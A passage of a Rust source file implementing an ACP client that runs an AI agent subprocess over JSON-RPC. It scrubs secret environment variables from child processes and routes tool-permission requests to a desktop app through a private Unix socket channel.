//! ACP client module — manages communication with an AI agent subprocess over stdio
//! using JSON-RPC 2.0 (newline-delimited / NDJSON).
//!
//! # Lifecycle
//! 1. [`AcpClient::spawn`] — launch agent binary as subprocess
//! 2. [`AcpClient::initialize`] — protocol version negotiation
//! 3. [`AcpClient::session_new`] — create session with MCP server config
//! 4. [`AcpClient::session_prompt_with_idle_timeout`] — send prompt with idle/hard deadline, return stop reason
//! 5. [`AcpClient::session_cancel`] / [`AcpClient::cancel_with_cleanup`] — cancel in-flight turn

use futures_util::StreamExt;
use tokio::io::AsyncWriteExt;
use tokio::process::{Child, ChildStdin, ChildStdout};
use tokio_util::codec::{FramedRead, LinesCodec, LinesCodecError};
use zeroize::Zeroizing;

#[path = "acp_input.rs"]
mod input;

use crate::luca_final_publisher::{FinalChunkAccumulator, FinalPublicationError};
use crate::observer::{ObserverContext, ObserverHandle};
use crate::usage::{TurnUsage, UsageTracker};

const LUCA_DESCENDANT_FORBIDDEN_ENV: &[&str] = &[
    "LUCA_RUNTIME_SESSION_MAP",
    "LUCA_RUNTIME_SESSION_IDENTITY_REF",
    "LUCA_RUNTIME_SESSION_RELAY_SCOPE",
    "BUZZ_PRIVATE_KEY",
    "NOSTR_PRIVATE_KEY",
    "BUZZ_AUTH_TAG",
    "BUZZ_ACP_PRIVATE_KEY",
    "BUZZ_API_TOKEN",
    "BUZZ_ACP_API_TOKEN",
    "BUZZ_ACP_SETUP_PAYLOAD",
    "LUCA_MANAGED_RESIDENT_PUBKEY",
    "LUCA_MANAGED_SESSION_EPOCH",
    "LUCA_MANAGED_OWNER_ATTESTATION",
    "LUCA_OPENCLAW_AGENT_ID",
    "LUCA_MANAGED_PERMISSION_FD",
    "LUCA_MANAGED_CONTINUITY_FD",
    "LUCA_MANAGED_COGNITION_FD",
    "LUCA_MANAGED_MCP_FD",
    "LUCA_MANAGED_PRESENTATION_FD",
    "LUCA_MANAGED_BINDING_REF",
    "LUCA_RUNTIME_SESSION_PURPOSE_STORE",
    "LUCA_MANAGED_RUNTIME_FAMILY",
    "BUZZ_ACP_REPOSITORY_MCP_COMMAND",
    "BUZZ_ACP_REPOSITORY_MCP_CONFIG",
    "BUZZ_ACP_COMMUNICATIONS_MCP_COMMAND",
    "BUZZ_ACP_COMMUNICATIONS_MCP_CONFIG",
    "BUZZ_ACP_ARTIFACT_MCP_COMMAND",
    "BUZZ_ACP_ARTIFACT_MCP_CONFIG",
    "BUZZ_ACP_ARTIFACT_MCP_SUPPORT",
    "BUZZ_ACP_ARTIFACT_MCP_PROBE_KEY",
    "BUZZ_ACP_DIRECT_PRIVATE_KEY",
    "BUZZ_ACP_DIRECT_MCP_ENABLED",
    "LUCA_COMMUNICATIONS_MODE",
    "LUCA_COMMUNICATIONS_ENDPOINT",
    "LUCA_COMMUNICATIONS_CAPABILITY",
    "LUCA_COMMUNICATIONS_CAPABILITY_GENERATION",
    "LUCA_COMMUNICATIONS_CONVERSATION_ID",
    "LUCA_COMMUNICATIONS_TURN_ID",
    "LUCA_COMMUNICATIONS_DISPATCH_RECEIPT_ID",
    "LUCA_COMMUNICATIONS_CANCELLATION_EPOCH",
    "LUCA_ARTIFACT_MODE",
    "LUCA_ARTIFACT_TURN_GATE",
    "LUCA_ARTIFACT_ENDPOINT",
    "LUCA_ARTIFACT_CAPABILITY",
    "LUCA_ARTIFACT_CAPABILITY_GENERATION",
    "LUCA_ARTIFACT_CONVERSATION_ID",
    "LUCA_ARTIFACT_TURN_ID",
    "LUCA_ARTIFACT_DISPATCH_RECEIPT_ID",
    "LUCA_ARTIFACT_CANCELLATION_EPOCH",
];

const ARTIFACT_TOOL_NAMES: &[&str] = &[
    "artifact_create",
    "artifact_update",
    "artifact_read",
    "artifact_list",
    "canvas_present",
    "preview_attach",
    "preview_detach",
    "quickchat_highlight",
    "resident_place_get",
    "resident_place_update",
];

#[cfg(unix)]
const MANAGED_PERMISSION_MAX_FRAME_BYTES: usize = 64 * 1024;
/// The desktop's card deadline plus the asking side's grace: one number in
/// one place (`luca_protocol::MANAGED_PERMISSION_TIMEOUT_SECS`).
#[cfg(unix)]
const MANAGED_PERMISSION_CLIENT_DEADLINE_SECS: u64 = luca_protocol::MANAGED_PERMISSION_TIMEOUT_SECS
    + luca_protocol::MANAGED_PERMISSION_CLIENT_GRACE_SECS;
#[cfg(unix)]
static MANAGED_PERMISSION_CLIENT: std::sync::OnceLock<std::sync::Arc<ManagedPermissionClient>> =
    std::sync::OnceLock::new();

/// The non-signing, inherited local channel used only for one managed ACP
/// permission request at a time. It is intentionally distinct from the
/// signing broker and carries no resident secret or signing capability.
#[cfg(unix)]
struct ManagedPermissionClient {
    channel: tokio::sync::Mutex<ManagedChannel>,
    resident_pubkey: luca_protocol::Hex64,
    session_epoch: luca_protocol::SafeU53,
    /// This client, so a withdrawal left half-written when its guard is
    /// dropped can be finished by a short task of its own.
    this: std::sync::Weak<ManagedPermissionClient>,
}

/// How long a task finishing a half-written withdrawal may take. The desktop
/// reads the channel continuously, so this is only ever a backstop.
#[cfg(unix)]
const MANAGED_WITHDRAWAL_FINISH: std::time::Duration = std::time::Duration::from_secs(5);

/// The writing end of the private channel, with one rule for every write on
/// it: a message that started is finished before another starts.
///
/// The desktop reads whole lines, so a message cut off part-way (its write
/// cancelled with the turn, or the socket full) would glue onto the next one
/// and the desktop would close the channel. Every message therefore goes
/// whole into `unwritten` first and is written from there; whatever a
/// cancelled or would-block write leaves stays there, and the next write on
/// the channel finishes it before its own message goes out.
#[cfg(unix)]
struct ManagedChannel {
    stream: tokio::net::UnixStream,
    unwritten: Vec<u8>,
}

#[cfg(unix)]
impl ManagedChannel {
    fn new(stream: tokio::net::UnixStream) -> Self {
        Self {
            stream,
            unwritten: Vec::new(),
        }
    }

    /// Put one whole message behind whatever is still going out.
    fn queue(&mut self, message: &[u8]) {
        self.unwritten.extend_from_slice(message);
    }

    /// Write as much as goes without waiting. An error is a real failure; a
    /// full socket just leaves the rest queued.
    fn write_ready(&mut self) -> std::io::Result<()> {
        while !self.unwritten.is_empty() {
            match self.stream.try_write(&self.unwritten) {
                Ok(0) => return Err(std::io::ErrorKind::WriteZero.into()),
                Ok(written) => {
                    self.unwritten.drain(..written);
                }
                Err(error) if error.kind() == std::io::ErrorKind::WouldBlock => return Ok(()),
                Err(error) => return Err(error),
            }
        }
        Ok(())
    }

    /// Write everything queued, waiting for room as needed. Cancel-safe:
    /// what is not written yet stays queued for the next write.
    async fn drain(&mut self) -> std::io::Result<()> {
        loop {
            self.write_ready()?;
            if self.unwritten.is_empty() {
                return Ok(());
            }
            self.stream.writable().await?;
        }
    }

    /// The channel, for reading the desktop's reply.
    fn stream(&mut self) -> &mut tokio::net::UnixStream {
        &mut self.stream
    }
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
struct ManagedPermissionDisplayFields {
    title: String,
    tool_call_id: Option<String>,
    action_preview: Option<String>,
    /// What the desktop's ledger matches a remembered rule against. Derived
    /// from the same tool call as the title, under the same bounds, and
    /// cached beside it so a request that arrives with only a tool-call id
    /// still carries the facts the earlier update named.
    match_fields: crate::managed_presentation::PermissionMatchFields,
}

const MAX_PERMISSION_DISPLAY_CACHE_ENTRIES: usize = 64;
const MAX_PERMISSION_DISPLAY_KEY_BYTES: usize = 128;

#[derive(Debug, Clone)]
struct CachedPermissionDisplay {
    kind: String,
    display: ManagedPermissionDisplayFields,
}

/// Synchronous, per-managed-turn projection of active ACP tool calls. Entries
/// contain display-safe strings only; raw inputs and diff bodies are never kept.
#[derive(Debug, Default)]
struct PermissionDisplayCache {
    session_id: Option<String>,
    entries: std::collections::HashMap<String, CachedPermissionDisplay>,
}

impl PermissionDisplayCache {
    fn clear(&mut self) {
        self.session_id = None;
        self.entries.clear();
    }

    fn observe(&mut self, msg: &serde_json::Value) {
        let Some(params) = msg.get("params").and_then(serde_json::Value::as_object) else {
            return;
        };
        let Some(session_id) = bounded_permission_cache_key(params.get("sessionId")) else {
            return;
        };
        if self.session_id.as_deref() != Some(session_id) {
            self.entries.clear();
            self.session_id = Some(session_id.to_owned());
        }
        let Some(update_value) = params.get("update") else {
            return;
        };
        let Some(update) = update_value.as_object() else {
            return;
        };
        let Some(tool_call_id) = bounded_permission_cache_key(update.get("toolCallId")) else {
            return;
        };
        let update_type = update
            .get("sessionUpdate")
            .and_then(serde_json::Value::as_str);
        let terminal = update
            .get("status")
            .and_then(serde_json::Value::as_str)
            .is_some_and(|status| matches!(status, "completed" | "failed" | "cancelled"));
        match update_type {
            Some("tool_call" | "tool_call_update") if terminal => {
                self.entries.remove(tool_call_id);
            }
            Some("tool_call") => self.replace(tool_call_id, update_value),
            Some("tool_call_update") => {
                if permission_update_has_action_fields(update) {
                    self.replace(tool_call_id, update_value);
                } else if let Some(kind) = update.get("kind") {
                    let compatible = kind.as_str().is_some_and(|kind| {
                        self.entries
                            .get(tool_call_id)
                            .is_some_and(|entry| entry.kind == kind)
                    });
                    if !compatible {
                        self.entries.remove(tool_call_id);
                    }
                }
            }
            _ => {}
        }
    }

    fn replace(&mut self, tool_call_id: &str, update: &serde_json::Value) {
        let kind = update
            .get("kind")
            .and_then(serde_json::Value::as_str)
            .filter(|kind| !kind.is_empty() && kind.len() <= MAX_PERMISSION_DISPLAY_KEY_BYTES);
        let display = crate::managed_presentation::permission_action_presentation(update);
        let Some((kind, (title, action_preview))) = kind.zip(display) else {
            self.entries.remove(tool_call_id);
            return;
        };
        let match_fields = crate::managed_presentation::permission_match_fields(update);
        if !self.entries.contains_key(tool_call_id)
            && self.entries.len() >= MAX_PERMISSION_DISPLAY_CACHE_ENTRIES
        {
            self.entries.clear();
        }
        self.entries.insert(
            tool_call_id.to_owned(),
            CachedPermissionDisplay {
                kind: kind.to_owned(),
                display: ManagedPermissionDisplayFields {
                    title,
                    tool_call_id: Some(tool_call_id.to_owned()),
                    action_preview,
                    match_fields,
                },
            },
        );
    }

    fn get(
        &self,
        session_id: &str,
        tool_call_id: &str,
        kind: &str,
    ) -> Option<ManagedPermissionDisplayFields> {
        if self.session_id.as_deref() != Some(session_id) {
            return None;
        }
        self.entries
            .get(tool_call_id)
            .filter(|entry| entry.kind == kind)
            .map(|entry| entry.display.clone())
    }
}

fn bounded_permission_cache_key(value: Option<&serde_json::Value>) -> Option<&str> {
    value
        .and_then(serde_json::Value::as_str)
        .filter(|value| !value.is_empty() && value.len() <= MAX_PERMISSION_DISPLAY_KEY_BYTES)
}

fn permission_update_has_action_fields(
    update: &serde_json::Map<String, serde_json::Value>,
) -> bool {
    ["title", "toolName", "rawInput", "locations", "content"]
        .iter()
        .any(|field| update.contains_key(*field))
}

#[cfg(unix)]
impl ManagedPermissionClient {
    fn from_inherited_fd() -> Result<Option<std::sync::Arc<Self>>, AcpError> {
        if let Some(client) = MANAGED_PERMISSION_CLIENT.get() {
            return Ok(Some(std::sync::Arc::clone(client)));
        }
        use nix::fcntl::{fcntl, FcntlArg, FdFlag};
        use std::os::fd::AsRawFd;

        let raw = match std::env::var("LUCA_MANAGED_PERMISSION_FD") {
            Ok(value) => value
                .parse::<i32>()
                .map_err(|_| AcpError::Protocol("invalid managed permission fd".into()))?,
            Err(std::env::VarError::NotPresent) => return Ok(None),
            Err(_) => return Err(AcpError::Protocol("invalid managed permission fd".into())),
        };
        if raw < 3 {
            return Err(AcpError::Protocol(
                "managed permission fd is not a dedicated descriptor".into(),
            ));
        }
        // Ensure a model/tool descendant cannot inherit the bootstrap fd. The
        // duplicated stream below also has close-on-exec set by Rust.
        let file = std::fs::File::open(format!("/dev/fd/{raw}"))
            .map_err(|error| AcpError::Protocol(format!("open managed permission fd: {error}")))?;
        fcntl(&file, FcntlArg::F_SETFD(FdFlag::FD_CLOEXEC)).map_err(|error| {
            AcpError::Protocol(format!("secure managed permission fd: {error}"))
        })?;
        if file.as_raw_fd() == raw {
            return Err(AcpError::Protocol(
                "managed permission fd was not duplicated".into(),
            ));
        }
        let stream = std::os::unix::net::UnixStream::from(std::os::fd::OwnedFd::from(file));
        nix::unistd::close(raw).map_err(|error| {
            AcpError::Protocol(format!("close managed permission bootstrap fd: {error}"))
        })?;
        stream.set_nonblocking(true).map_err(AcpError::Io)?;
        let resident_pubkey = std::env::var("LUCA_MANAGED_RESIDENT_PUBKEY")
            .ok()
            .and_then(|value| luca_protocol::Hex64::parse(value).ok())
            .ok_or_else(|| {
                AcpError::Protocol("managed permission channel missing resident binding".into())
            })?;
        let session_epoch = std::env::var("LUCA_MANAGED_SESSION_EPOCH")
            .ok()
            .and_then(|value| value.parse::<u64>().ok())
            .and_then(|value| luca_protocol::SafeU53::new(value).ok())
            .ok_or_else(|| {
                AcpError::Protocol("managed permission channel missing session binding".into())
            })?;
        let client = Self::new(
            tokio::net::UnixStream::from_std(stream).map_err(AcpError::Io)?,
            resident_pubkey,
            session_epoch,
        );
        // All pool slots share one serialized request/response reader. A
        // racing startup slot discards its duplicate and adopts the winner.
        let _ = MANAGED_PERMISSION_CLIENT.set(std::sync::Arc::clone(&client));
        Ok(Some(std::sync::Arc::clone(
            MANAGED_PERMISSION_CLIENT.get().unwrap_or(&client),
        )))
    }

    /// A client over an already-secured stream.
    fn new(
        stream: tokio::net::UnixStream,
        resident_pubkey: luca_protocol::Hex64,
        session_epoch: luca_protocol::SafeU53,
    ) -> std::sync::Arc<Self> {
        std::sync::Arc::new_cyclic(|this| Self {
            channel: tokio::sync::Mutex::new(ManagedChannel::new(stream)),
            resident_pubkey,
            session_epoch,
            this: this.clone(),
        })
    }

    /// Get the channel and put one request on it for the person.
    ///
    /// Waiting for the channel (another turn's card is open on it) is not
    /// the person's wait, and it ends at `mark`'s bound, the turn's own hard
    /// deadline, with no card raised. The guard is in place before the first
    /// byte goes out, so however this is left, the desktop is never left with
    /// a card nobody waits for (see [`OpenManagedRequest`]). The person's wait
    /// begins once the request has been written.
    async fn open_request<'a>(
        &'a self,
        message: Vec<u8>,
        turn_id: &luca_protocol::OpaqueId,
        acp_request_id: &str,
        mark: &mut crate::person_wait::PersonWaitMark,
    ) -> Result<OpenManagedRequest<'a>, AcpError> {
        let channel = match mark.lock_until() {
            Some(until) => {
                let got = tokio::time::timeout_at(until, self.channel.lock()).await;
                mark.channel_activity(tokio::time::Instant::now());
                got.map_err(|_| {
                    AcpError::Protocol(
                        "managed request channel stayed busy past the turn's limit".into(),
                    )
                })?
            }
            None => {
                let got = self.channel.lock().await;
                mark.channel_activity(tokio::time::Instant::now());
                got
            }
        };
        let mut open = OpenManagedRequest::new(channel, self.this.clone(), turn_id, acp_request_id);
        open.send_request(&message).await?;
        mark.written(tokio::time::Instant::now());
        Ok(open)
    }

    #[allow(clippy::too_many_arguments)]
    async fn decide(
        &self,
        turn_id: &str,
        conversation_id: &str,
        dispatch_receipt_id: Option<&str>,
        acp_request_id: &serde_json::Value,
        display: ManagedPermissionDisplayFields,
        options: Vec<luca_protocol::ManagedPermissionOptionV1>,
        mark: &mut crate::person_wait::PersonWaitMark,
    ) -> Result<luca_protocol::ManagedPermissionDecisionV1, AcpError> {
        use tokio::io::{AsyncBufReadExt, BufReader};
        let match_fields = display.match_fields;
        let request = luca_protocol::ManagedPermissionRequestV1 {
            protocol: luca_protocol::MANAGED_PERMISSION_PROTOCOL.into(),
            resident_pubkey: self.resident_pubkey.clone(),
            session_epoch: self.session_epoch,
            turn_id: luca_protocol::OpaqueId::parse(turn_id)
                .map_err(|_| AcpError::Protocol("invalid managed turn id".into()))?,
            conversation_id: luca_protocol::OpaqueId::parse(conversation_id)
                .map_err(|_| AcpError::Protocol("invalid managed conversation id".into()))?,
            acp_request_id: serde_json::to_string(acp_request_id).map_err(AcpError::Json)?,
            title: display.title,
            tool_call_id: display.tool_call_id,
            action_preview: display.action_preview,
            options,
            // An absent field is the same request an older harness sent: the
            // desktop reads it as "nothing here a rule could be keyed on" and
            // offers only Once.
            dispatch_receipt_id: dispatch_receipt_id
                .and_then(|value| luca_protocol::OpaqueId::parse(value).ok()),
            tool_kind: match_fields.tool_kind,
            activity_kind: match_fields.activity_kind,
            tool_name: match_fields.tool_name,
            mcp_server: match_fields.mcp_server,
            mcp_tool: match_fields.mcp_tool,
            command_token: match_fields.command_token,
            command_argv_prefix: match_fields.command_argv_prefix,
            command_segments: match_fields.command_segments,
            path: match_fields.path,
            domain: match_fields.domain,
            write: match_fields.write,
        };
        request
            .validate()
            .map_err(|error| AcpError::Protocol(error.to_string()))?;
        let mut bytes = serde_json::to_vec(&request).map_err(AcpError::Json)?;
        if bytes.len() > MANAGED_PERMISSION_MAX_FRAME_BYTES {
            return Err(AcpError::Protocol(
                "managed permission request exceeds bound".into(),
            ));
        }
        bytes.push(b'\n');
        // From here the card is open. Any way out but the desktop's own reply
        // withdraws it (see `OpenManagedRequest`).
        let mut open = self
            .open_request(bytes, &request.turn_id, &request.acp_request_id, mark)
            .await?;
        let mut reader = BufReader::new(open.stream());
        let deadline = tokio::time::Instant::now()
            + std::time::Duration::from_secs(MANAGED_PERMISSION_CLIENT_DEADLINE_SECS);
        let decision = loop {
            let mut line = String::new();
            let Ok(count) = tokio::time::timeout_at(deadline, reader.read_line(&mut line)).await
            else {
                // The card's whole limit ran out with no reply at all.
                mark.expired();
                return Err(AcpError::Timeout(std::time::Duration::from_secs(
                    MANAGED_PERMISSION_CLIENT_DEADLINE_SECS,
                )));
            };
            let count = count?;
            if count == 0 || line.len() > MANAGED_PERMISSION_MAX_FRAME_BYTES {
                return Err(AcpError::Protocol(
                    "managed permission channel closed or exceeded bound".into(),
                ));
            }
            let Ok(decision) =
                serde_json::from_str::<luca_protocol::ManagedPermissionDecisionV1>(&line)
            else {
                continue;
            };
            if decision.validate_for(&request).is_ok() {
                break decision;
            }
            tracing::warn!(target: "acp::permission", "discarded stale managed permission response");
        };
        // A "cancelled" that comes only once the card has been open its whole
        // limit is the card running out, not the person answering.
        if decision.disposition == luca_protocol::ManagedPermissionDispositionV1::Cancelled
            && mark.ran_out(tokio::time::Instant::now())
        {
            mark.expired();
        }
        drop(reader);
        open.answered();
        Ok(decision)
    }
}

/// The private channel, held for one request that is open for the person.
///
/// The channel carries one request at a time and the desktop serves it in
/// order, so a request this side stops waiting for must not be left open
/// there: the card would stay up answering nothing, and every later card from
/// this resident would queue behind it until it expired. The guard exists
/// before the request's first byte is written. If it is dropped before
/// [`answered`](Self::answered) — the turn was cancelled and its future
/// dropped, the wait ran out, the channel failed — then:
/// - if none of the request went out, it is taken back off the channel and
///   nothing is withdrawn;
/// - otherwise one withdrawal naming only that request's own ids is queued
///   behind it (so the request is finished first, and a cut-off request can
///   never glue onto the next message), while this side still holds the
///   channel, so nothing can come between the two.
///
/// `Drop` cannot await, so it writes what goes at once; if a tail is left and
/// a runtime is at hand, a short task finishes it, and in any case the next
/// write on the channel finishes it first.
#[cfg(unix)]
struct OpenManagedRequest<'a> {
    channel: tokio::sync::MutexGuard<'a, ManagedChannel>,
    client: std::sync::Weak<ManagedPermissionClient>,
    withdrawal: Option<Vec<u8>>,
    /// The request's length once it was queued on an otherwise empty channel.
    request_len: Option<usize>,
}

#[cfg(unix)]
impl<'a> OpenManagedRequest<'a> {
    fn new(
        channel: tokio::sync::MutexGuard<'a, ManagedChannel>,
        client: std::sync::Weak<ManagedPermissionClient>,
        turn_id: &luca_protocol::OpaqueId,
        acp_request_id: &str,
    ) -> Self {
        let withdrawal = serde_json::to_vec(&luca_protocol::ManagedRequestWithdrawalV1::new(
            turn_id.clone(),
            acp_request_id.to_owned(),
        ))
        .ok()
        .map(|mut frame| {
            frame.push(b'\n');
            frame
        });
        Self {
            channel,
            client,
            withdrawal,
            request_len: None,
        }
    }

    /// Write the request itself, after whatever an earlier message left.
    async fn send_request(&mut self, message: &[u8]) -> Result<(), AcpError> {
        // Finish an earlier message first, so the request goes out on an
        // empty channel and "none of it went out" can be told exactly.
        self.channel.drain().await?;
        self.request_len = Some(message.len());
        self.channel.queue(message);
        self.channel.drain().await?;
        Ok(())
    }

    /// The desktop replied to this request itself: nothing to withdraw.
    fn answered(&mut self) {
        self.withdrawal = None;
    }

    /// The channel, for reading the reply.
    fn stream(&mut self) -> &mut tokio::net::UnixStream {
        self.channel.stream()
    }
}

#[cfg(unix)]
impl Drop for OpenManagedRequest<'_> {
    fn drop(&mut self) {
        let Some(frame) = self.withdrawal.take() else {
            return;
        };
        let Some(request_len) = self.request_len else {
            // The request was never queued: there is nothing to withdraw.
            return;
        };
        if self.channel.unwritten.len() == request_len {
            // Not one byte of it went out: take it back instead.
            self.channel.unwritten.clear();
            return;
        }
        self.channel.queue(&frame);
        if self.channel.write_ready().is_err() {
            // Body-free: the frame holds ids only, and none are logged.
            tracing::warn!(
                target: "acp::permission",
                "managed request withdrawal could not be written"
            );
            return;
        }
        if self.channel.unwritten.is_empty() {
            return;
        }
        let (Some(client), Ok(runtime)) =
            (self.client.upgrade(), tokio::runtime::Handle::try_current())
        else {
            return;
        };
        // The guard is released when this returns; the task then takes the
        // channel and finishes the tail, unless a newer write did first.
        runtime.spawn(async move {
            let finish = async {
                let mut channel = client.channel.lock().await;
                channel.drain().await
            };
            if !matches!(
                tokio::time::timeout(MANAGED_WITHDRAWAL_FINISH, finish).await,
                Ok(Ok(()))
            ) {
                tracing::warn!(
                    target: "acp::permission",
                    "managed request withdrawal could not be finished"
                );
            }
        });
    }
}

/// The error a turn ends with when a card for the person ran out its whole
/// limit unanswered. It takes the idle path on purpose: the pool cancels the
/// prompt cleanly and keeps the agent, and a managed channel turn that ends
/// this way is shown as failed and is never retried on its own, so the person
/// is not asked the same thing again.
fn card_ran_out() -> AcpError {
    tracing::warn!("a card for the person ran out unanswered — ending the turn");
    AcpError::IdleTimeout(std::time::Duration::from_secs(
        luca_protocol::MANAGED_PERMISSION_TIMEOUT_SECS,
    ))
}

/// The error a prompt returns when one of its two limits runs out.
fn turn_clock_error(
    expiry: crate::person_wait::TurnClockExpiry,
    idle_timeout: std::time::Duration,
) -> AcpError {
    match expiry {
        crate::person_wait::TurnClockExpiry::Idle => {
            tracing::warn!("idle timeout ({idle_timeout:?}) — no agent activity");
            AcpError::IdleTimeout(idle_timeout)
        }
        crate::person_wait::TurnClockExpiry::Hard { silence } => {
            tracing::warn!("hard turn timeout exceeded (silence {silence:?})");
            AcpError::HardTimeout { silence }
        }
    }
}

fn is_luca_descendant_forbidden_env(key: &str) -> bool {
    LUCA_DESCENDANT_FORBIDDEN_ENV
        .iter()
        .any(|forbidden| key.eq_ignore_ascii_case(forbidden))
}

/// Remove managed signing and broker bootstrap coordinates from a child command.
/// Shared with disposable discovery children so they keep the same isolation.
pub(crate) fn scrub_luca_descendant_environment(
    command: &mut tokio::process::Command,
    managed_identity: bool,
) {
    if !managed_identity {
        return;
    }
    for key in LUCA_DESCENDANT_FORBIDDEN_ENV {
        command.env_remove(key);
    }
}

/// Maximum allowed size of a single NDJSON line from the agent's stdout.
/// Lines exceeding this limit are rejected to prevent OOM from rogue agents.
const MAX_LINE_SIZE: usize = 10_000_000; // 10 MB

/// An MCP server configuration passed to `session/new`.
///
/// Corresponds to the `McpServerStdio` variant in the ACP schema.
/// All four fields are **required** by the schema (`args` and `env` may be empty arrays).
#[derive(Clone, serde::Serialize)]
pub struct McpServer {
    pub name: String,
    pub command: String,
    pub args: Vec<String>,
    pub env: Vec<EnvVar>,
}

/// A single environment variable for an MCP server.
impl std::fmt::Debug for McpServer {
    fn fmt(&self, formatter: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        formatter
            .debug_struct("McpServer")
            .field("name", &self.name)
            .field("command", &self.command)
            .field("args", &self.args)
            .field(
                "env_names",
                &self.env.iter().map(|item| &item.name).collect::<Vec<_>>(),
            )
            .finish()
    }
}

#[derive(Clone, serde::Serialize)]
pub struct EnvVar {
    pub name: String,
    pub value: String,
}

impl std::fmt::Debug for EnvVar {
    fn fmt(&self, formatter: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        formatter
            .debug_struct("EnvVar")
            .field("name", &self.name)
            .field("value", &"[REDACTED]")
            .finish()
    }
}

/// Stop reason returned by `session/prompt` when the agent finishes a turn.
///
/// Maps to the `stopReason` field in the `SessionPromptResponse`.
#[derive(Debug, Clone, PartialEq)]
pub enum StopReason {
    /// Agent completed the turn normally (`"end_turn"`).
    EndTurn,
    /// Turn was cancelled via `session/cancel` (`"cancelled"`).
    Cancelled,
    /// Agent hit its token limit (`"max_tokens"`).
    MaxTokens,
    /// Agent hit its per-turn request limit (`"max_turn_requests"`).
    MaxTurnRequests,
    /// Agent refused the prompt (`"refusal"`).
    /// Note: refused turns are dropped from history by the agent.
    Refusal,
}

impl StopReason {
    /// Parse a `stopReason` string from the ACP wire format.
    ///
    /// Matching is case-insensitive so agents that send `"END_TURN"` or
    /// `"Cancelled"` are handled correctly without a protocol error.
    pub fn from_str(s: &str) -> Option<Self> {
        match s.to_ascii_lowercase().as_str() {
            "end_turn" => Some(Self::EndTurn),
            "cancelled" => Some(Self::Cancelled),
            "max_tokens" => Some(Self::MaxTokens),
            "max_turn_requests" => Some(Self::MaxTurnRequests),
            "refusal" => Some(Self::Refusal),
            _ => None,
        }
    }
}

/// Errors that can occur in the ACP client.
#[derive(Debug, thiserror::Error)]
pub enum AcpError {
    #[error("IO error: {0}")]
    Io(#[from] std::io::Error),

    #[error("JSON error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("Agent process exited unexpectedly")]
    AgentExited,

    #[error("Idle timeout — no agent activity for {0:?}")]
    IdleTimeout(std::time::Duration),

    #[error("Hard turn timeout exceeded (silence {silence:?})")]
    HardTimeout { silence: std::time::Duration },

    #[error("Agent did not stop within {0:?} after cancellation")]
    CancelDrainTimeout(std::time::Duration),

    #[error("Request timeout — agent did not respond within {0:?}")]
    Timeout(std::time::Duration),

    #[error("Write timeout — agent stopped reading stdin (blocked for {0:?})")]
    WriteTimeout(std::time::Duration),

    #[error("Protocol error: {0}")]
    Protocol(String),

    #[error("Agent reported error (code {code}): {message}")]
    AgentError { code: i64, message: String },
}

/// Build an [`AcpError::AgentError`] from a JSON-RPC error object,
/// preserving the numeric code. When the `message` field is missing or
/// non-string, fall back to the full JSON object so provider-specific
/// detail (e.g. a `data` field) is not lost.
fn agent_error_from_json(error: &serde_json::Value) -> AcpError {
    let code = error.get("code").and_then(|c| c.as_i64()).unwrap_or(-32000);
    let message = match error.get("message").and_then(|m| m.as_str()) {
        Some(m) => m.to_string(),
        None => error.to_string(),
    };
    AcpError::AgentError { code, message }
}

fn build_initialize_params(protocol_version: u32) -> serde_json::Value {
    serde_json::json!({
        "protocolVersion": protocol_version,
        "clientCapabilities": build_client_capabilities(),
        "clientInfo": {
            "name": "buzz-acp",
            "version": env!("CARGO_PKG_VERSION")
        },
    })
}

/// ACP client that owns an agent subprocess and communicates over its stdio.
///
/// One `AcpClient` per agent process. Multiple sessions can be created on the
/// same client via repeated calls to [`session_new`](AcpClient::session_new).
pub struct AcpClient {
    /// The agent child process (kept alive to prevent zombie).
    child: Child,
    /// Write end of the agent's stdin pipe.
    stdin: Option<ChildStdin>,
    /// Framed reader over the agent's stdout pipe (line-oriented, bounded).
    /// Uses `LinesCodec::new_with_max_length` to enforce MAX_LINE_SIZE at the
    /// read level — prevents OOM from rogue agents writing infinite non-newline bytes.
    reader: FramedRead<ChildStdout, LinesCodec>,
    /// Monotonically increasing JSON-RPC request id counter.
    /// Harness-generated IDs are always numeric.
    next_id: u64,
    /// The id of a `session/request_permission` request that has been received
    /// but not yet responded to. Stored as `serde_json::Value` because JSON-RPC 2.0
    /// permits both numeric and string IDs from the agent.
    /// Used by [`cancel_with_cleanup`](AcpClient::cancel_with_cleanup) to send
    /// a `cancelled` outcome before the agent returns from `session/prompt`.
    pending_permission_id: Option<serde_json::Value>,
    /// Whether we have already sent a response to the pending permission request.
    /// Guards against double-response if a timeout fires after the allow_once
    /// response was written but before `pending_permission_id` was cleared.
    permission_responded: bool,
    #[cfg(unix)]
    managed_permission: Option<std::sync::Arc<ManagedPermissionClient>>,
    managed_identity: bool,
    /// Relay-free diagnostic clients can fail closed on every permission
    /// request without pretending to be a desktop-managed resident.
    deny_unmanaged_permissions: bool,
    managed_turn_id: Option<String>,
    managed_conversation_id: Option<String>,
    /// The dispatch receipt for the turn, when it has one. This is how the
    /// desktop finds the dispatch row — and from it the project a remembered
    /// permission is anchored to; the harness turn id is a fresh UUID that
    /// means nothing outside this process.
    managed_dispatch_receipt_id: Option<String>,
    permission_display_cache: PermissionDisplayCache,
    /// The JSON-RPC id of the most recently sent `session/prompt` request.
    /// Used by [`cancel_with_cleanup`] to drain the correct response.
    /// Set in [`session_prompt_with_idle_timeout`]; consumed in [`cancel_with_cleanup`].
    last_prompt_id: Option<u64>,
    /// Hard deadline for the current turn, set by `session_prompt_with_idle_timeout`.
    /// Inherited by `cancel_with_cleanup` so the drain loop shares the same budget
    /// rather than starting a fresh timer (prevents double-jeopardy).
    current_hard_deadline: Option<tokio::time::Instant>,
    /// Optional local observer feed used by the desktop app.
    observer: Option<ObserverHandle>,
    /// Pool slot index for this agent process.
    observer_agent_index: Option<usize>,
    /// Best-effort context attached to raw ACP wire events.
    observer_context: ObserverContext,
    /// Fail-closed observer state for a process that has received an Artifact
    /// Canvas MCP projection. This state is deliberately sticky for the
    /// process lifetime so delayed or out-of-order adapter frames cannot escape
    /// after a rejected projection is retried without the sidecar.
    artifact_observer: ArtifactObserverState,
    /// Most recently observed `_meta.goose.activeRunId` from a
    /// `session/update` notification of kind `session_info_update`.
    ///
    /// Both goose and buzz-agent emit `session_info_update` with this field;
    /// goose emits it whenever it starts or clears an active prompt run
    /// (`crates/goose/src/acp/server.rs:2277` `send_active_run_update`).
    /// Required as `expectedRunId` when calling the non-standard
